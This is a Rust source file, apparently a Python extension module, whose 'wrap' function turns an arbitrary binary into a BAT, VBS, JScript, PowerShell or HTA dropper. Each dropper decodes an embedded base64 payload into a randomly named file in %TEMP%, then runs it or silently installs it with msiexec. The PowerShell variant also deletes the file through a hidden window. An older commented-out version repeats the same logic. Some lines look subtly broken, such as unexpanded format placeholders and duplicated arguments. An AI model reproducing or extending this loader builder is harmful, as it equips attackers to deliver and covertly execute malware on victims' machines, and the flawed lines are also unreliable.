

// use pyo3::prelude::*;
// use base64::{Engine as _, engine::general_purpose};

// /// Max chars per echo line for BAT (cmd.exe line limit is 8191)
// const BAT_CHUNK: usize = 2000;

// pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
//     let b64 = general_purpose::STANDARD.encode(&data);

//     match format {
//         // ---------- BAT: chunked base64 + certutil decode + silent launch ----------
//         "bat" => {
//             let mut s = String::from(
//                 "@echo off\r\n\
//                  set \"R=%RANDOM%\"\r\n\
//                  set \"E=%TEMP%\\~gv%R%.exe\"\r\n\
//                  set \"B=%TEMP%\\~gb%R%.b64\"\r\n\
//                  type nul>\"%B%\"\r\n",
//             );
//             // Write the base64 in chunks so we never hit cmd's line limit
//             for chunk in b64.as_bytes().chunks(BAT_CHUNK) {
//                 s.push_str(&format!("echo {}>>\"%B%\"\r\n", String::from_utf8_lossy(chunk)));
//             }
//             s.push_str(
//                 "certutil -f -decode \"%B%\" \"%E%\" >nul\r\n\
//                  del /f /q \"%B%\" >nul 2>&1\r\n\
//                  start \"\" \"%E%\"\r\n",
//             );
//             Ok(s)
//         }

//         // ---------- VBS: MSXML base64 decode -> ADODB stream -> run ----------
//         "vbs" => Ok(format!(
//             "Dim b: b=\"{b64}\"\r\n\
//              Dim x: Set x=CreateObject(\"MSXML2.DOMDocument.3.0\")\r\n\
//              Dim n: Set n=x.createElement(\"b64\")\r\n\
//              n.dataType=\"bin.base64\"\r\n\
//              n.text=b\r\n\
//              Randomize\r\n\
//              Dim w: Set w=CreateObject(\"WScript.Shell\")\r\n\
//              Dim p: p=w.ExpandEnvironmentStrings(\"%TEMP%\\\\\")&\"~gv\"&Int(Rnd()*100000000)&\".exe\"\r\n\
//              Dim st: Set st=CreateObject(\"ADODB.Stream\")\r\n\
//              st.Type=1\r\n\
//              st.Open\r\n\
//              st.Write n.nodeTypedValue\r\n\
//              st.SaveToFile p,2\r\n\
//              st.Close\r\n\
//              w.Run chr(34)&p&chr(34),1,False\r\n",
//             b64 = b64
//         )),

//         // ---------- PS1: base64 -> write temp exe -> run + wait-then-delete helper ----------
//         "ps1" => Ok(format!(
//             "$b='{b64}'\r\n\
//              $p=\"$env:TEMP\\~gv$([guid]::NewGuid().ToString('N').Substring(0,8)).exe\"\r\n\
//              [IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b))\r\n\
//              $id=(Start-Process $p -PassThru).Id\r\n\
//              Start-Process powershell -WindowStyle Hidden -ArgumentList '-NoProfile','-Command',\"Wait-Process -Id $id; Remove-Item '$p' -Force\"\r\n",
//             b64 = b64
//         )),

//         // ---------- JS: MSXML decode -> ADODB stream -> run WITHOUT wait ----------
//         "js" => Ok(format!(
//             "var b='{b64}';\r\n\
//              var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\r\n\
//              var n=x.createElement('b64');\r\n\
//              n.dataType='bin.base64';\r\n\
//              n.text=b;\r\n\
//              var w=new ActiveXObject('WScript.Shell');\r\n\
//              var p=w.ExpandEnvironmentStrings('%TEMP%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.exe';\r\n\
//              var s=new ActiveXObject('ADODB.Stream');\r\n\
//              s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\r\n\
//              w.Run('\"'+p+'\"',1,false);\r\n",
//             b64 = b64
//         )),

//         // ---------- HTA: same as JS, wrapped in HTML, closes window after ----------
//         "hta" => Ok(format!(
//             "<html><body><script>\r\n\
//              var b='{b64}';\r\n\
//              var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\r\n\
//              var n=x.createElement('b64');\r\n\
//              n.dataType='bin.base64';\r\n\
//              n.text=b;\r\n\
//              var w=new ActiveXObject('WScript.Shell');\r\n\
//              var p=w.ExpandEnvironmentStrings('%TEMP%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.exe';\r\n\
//              var s=new ActiveXObject('ADODB.Stream');\r\n\
//              s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\r\n\
//              w.Run('\"'+p+'\"',1,false);\r\n\
//              window.close();\r\n\
//              </script></body></html>",
//             b64 = b64
//         )),

//         _ => Ok("Unknown".to_string()),
//     }
// }


use pyo3::prelude::*;
use base64::{Engine as _, engine::general_purpose};

const BAT_CHUNK: usize = 2000;

pub fn wrap(data: Vec<u8>, format_str: &str, use_msi_install: bool) -> PyResult<String> {
    let b64 = general_purpose::STANDARD.encode(&data);
    
    let ext = if use_msi_install { "msi" } else { "exe" };

    match format_str {
        // ---------- BAT ----------
        "bat" => {
            let run_cmd = if use_msi_install {
                "msiexec /xoff /i \"%E%\" /qn /norestart"
            } else {
                "start \"\" \"%E%\""
            };

            let mut s = String::from(
                "@echo off\n\
                set \"R=%RANDOM%\"\n\
                set \"E=%TEMP%\\~gv%R%.%ext%\"\n\
                set \"B=%TEMP%\\~gb%R%.b64\"\n\
                type nul>\"%B%\"\n",
            );

            for chunk in b64.as_bytes().chunks(BAT_CHUNK) {
                s.push_str(&format!("echo {}>>\"%B%\"\n", String::from_utf8_lossy(chunk)));
            }

            s.push_str(&format!(
                "certutil -f -decode \"%B%\" \"%E%\" >nul\n\
                 del /f /q \"%B%\" >nul 2>&1\n\
                 {}\n\
                 sleep 5\n",
                run_cmd
            ));

            Ok(s)
        },

        // ---------- VBS ----------
        "vbs" => {
            // Note: VBS uses single quotes inside double-quoted strings to avoid escaping issues
            let vbs_run = if use_msi_install {
                String::from("w.Run \"msiexec /i \" & chr(34) & p & chr(34) & \" /qn /norestart\", 0, True")
            } else {
                String::from("w.Run chr(34) & p & chr(34), 0, True")
            };

            Ok(format!(
                "Dim b: b=\"{b64}\"\n\
                Dim x: Set x=CreateObject(\"MSXML2.DOMDocument.3.0\")\n\
                Dim n: Set n=x.createElement(\"b64\")\n\
                n.dataType=\"bin.base64\"\n\
                n.text=b\n\
                Randomize\n\
                Dim w: Set w=CreateObject(\"WScript.Shell\")\n\
                Dim p: p=w.ExpandEnvironmentStrings(\"%TEMP%\\\\\")&\"~gv\"&Int(Rnd()*100000000)&\".{ext}\"\n\
                Dim st: Set st=CreateObject(\"ADODB.Stream\")\n\
                st.Type=1\n\
                st.Open\n\
                st.Write n.nodeTypedValue\n\
                st.SaveToFile p,2\n\
                st.Close\n\
                {vbs_run}\n",
                b64 = b64,
                ext = ext,
                vbs_run = vbs_run
            ))
        },

        // ---------- JS ----------
        "js" => {
            let js_run = if use_msi_install {
                String::from("w.Run('msiexec /i ' + '\"' + p + '\"' + ' /qn /norestart', 0, true)")
            } else {
                String::from("w.Run('\"' + p + '\"', 0, true)")
            };

            Ok(format!(
                "var b='{b64}';\n\
                var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\n\
                var n=x.createElement('b64');\n\
                n.dataType='bin.base64';\n\
                n.text=b;\n\
                var w=new ActiveXObject('WScript.Shell');\n\
                var p=w.ExpandEnvironmentStrings('%%TEMP%%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.{ext}';\n\
                var s=new ActiveXObject('ADODB.Stream');\n\
                s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\n\
                {js_run}\n",
                b64 = b64,
                ext = ext,
                js_run = js_run
            ))
        },

        // ---------- PS1 ----------
        "ps1" => {
            let ps1_run = if use_msi_install {
                String::from("Start-Process msiexec -ArgumentList '/i', '$p', '/qn', '/norestart' -PassThru | Select-Object -ExpandProperty Id")
            } else {
                String::from("Start-Process $p -PassThru | Select-Object -ExpandProperty Id")
            };

            Ok(format!(
                "$b='{b64}'\n\
                $p = [System.IO.Path]::Combine($env:TEMP, [System.Guid]::NewGuid().ToString()) + '.{ext}'\n\
                [IO.File]::WriteAllBytes($p, [Convert]::FromBase64String($b))\n\
                $id = {ps1_run}\n\
                start-process powershell -WindowStyle Hidden -ArgumentList '-NoProfile','-Command','Wait-Process -Id {{0}}; Remove-Item '$p' -Force' -ArgumentList $id\n",
                b64 = b64,
                ext = ext,
                ps1_run = ps1_run
            ))
        },

        // ---------- HTA ----------
        "hta" => {
            let hta_run = if use_msi_install {
                String::from("w.Run('msiexec /i ' + '\"' + p + '\"' + ' /qn /norestart', 0, true)")
            } else {
                String::from("w.Run('\"' + p + '\"', 0, true)")
            };

            Ok(format!(
                "<html><body><script>\n\
                var b='{b64}';\n\
                var x=new ActiveXObject('MSXML2.DOMDocument.3.0');\n\
                var n=x.createElement('b64');\n\
                n.dataType='bin.base64';\n\
                n.text=b;\n\
                var w=new ActiveXObject('WScript.Shell');\n\
                var p=w.ExpandEnvironmentStrings('%%TEMP%%\\\\')+'~gv'+((Math.random()*100000000)|0)+'.{ext}';\n\
                var s=new ActiveXObject('ADODB.Stream');\n\
                s.Type=1;s.Open();s.Write(n.nodeTypedValue);s.SaveToFile(p,2);s.Close();\n\
                {hta_run}\n\
                window.close();\n\
                </script></body></html>",
                b64 = b64,
                ext = ext,
                hta_run = hta_run
            ))
        },

        _ => Ok("Unknown".to_string()),
    }
}
